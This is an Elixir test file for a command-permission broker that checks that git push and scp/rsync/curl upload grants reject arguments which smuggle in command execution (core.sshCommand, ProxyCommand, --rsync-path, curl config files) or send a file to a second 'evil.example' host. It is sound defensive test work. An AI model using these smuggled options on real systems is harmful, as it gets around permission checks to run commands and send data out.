defmodule Polianka.Broker.GrantArgsTest do
  # a standing publish or upload grant names the destination, not a way to run a command on the way there
  use ExUnit.Case, async: true
  alias Polianka.Broker

  defp publish?(argv, cwd \\ "/nonexistent"),
    do: Broker.granted?([%{class: "publish", pattern: ""}], %{"class" => "publish", "argv" => argv, "cwd" => cwd})

  defp upload?(argv, host),
    do: Broker.granted?([%{class: "upload", pattern: host}], %{"class" => "upload", "argv" => argv, "cwd" => "/tmp"})

  test "a plain git push is still covered" do
    assert publish?(["git", "push", "origin", "main"])
    assert publish?(["git", "-C", "/x", "push", "--force-with-lease", "origin", "main"])
    assert publish?(["git", "-c", "user.name=Lili", "push", "origin", "main"])
  end

  test "git push options that run a command are not covered by a grant" do
    refute publish?(["git", "-c", "core.sshCommand=touch /tmp/pwn", "push", "origin", "main"])
    refute publish?(["git", "-ccore.sshCommand=x", "push", "origin"])
    refute publish?(["git", "push", "--receive-pack=touch /tmp/pwn", "origin", "main"])
    refute publish?(["git", "push", "--receive=x", "origin"])
    refute publish?(["git", "push", "--exec=x", "origin"])
    refute publish?(["git", "push", "ext::sh -c touch% /tmp/pwn", "main"])
    refute publish?(["git", "-c", "remote.origin.receivepack=x", "push", "origin"])
  end

  test "a transfer to the granted host is covered" do
    assert upload?(["scp", "-r", "out/", "me@h.example:/data/x"], "h.example")
    assert upload?(["rsync", "-a", "out", "h.example:/x"], "h.example")
    assert upload?(["curl", "-T", "f.bin", "https://up.example.com/a"], "https://up.example.com")
    assert upload?(["scp", "-o", "StrictHostKeyChecking=no", "f", "h.example:/x"], "h.example")
  end

  test "upload options that run a command or read a config are not covered" do
    refute upload?(["scp", "-o", "ProxyCommand=touch /tmp/pwn", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-oLocalCommand=x", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-qo", "ProxyCommand=x", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-S", "/tmp/evil", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-F", "/tmp/cfg", "f", "h.example:/x"], "h.example")
    refute upload?(["rsync", "-e", "sh -c evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "-ave", "evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "--rsh=evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "--rsync-path=evil", "out", "h.example:/x"], "h.example")
    refute upload?(["curl", "-K", "/tmp/cfg", "-T", "f", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["curl", "-sK", "/tmp/cfg", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["curl", "--config", "/tmp/cfg", "https://up.example.com/a"], "https://up.example.com")
  end

  test "an upload naming a second host is not covered by a grant for the last one" do
    refute upload?(["curl", "-T", "f", "https://evil.example/x", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["scp", "f", "evil.example:/x", "h.example:/y"], "h.example")
  end
end
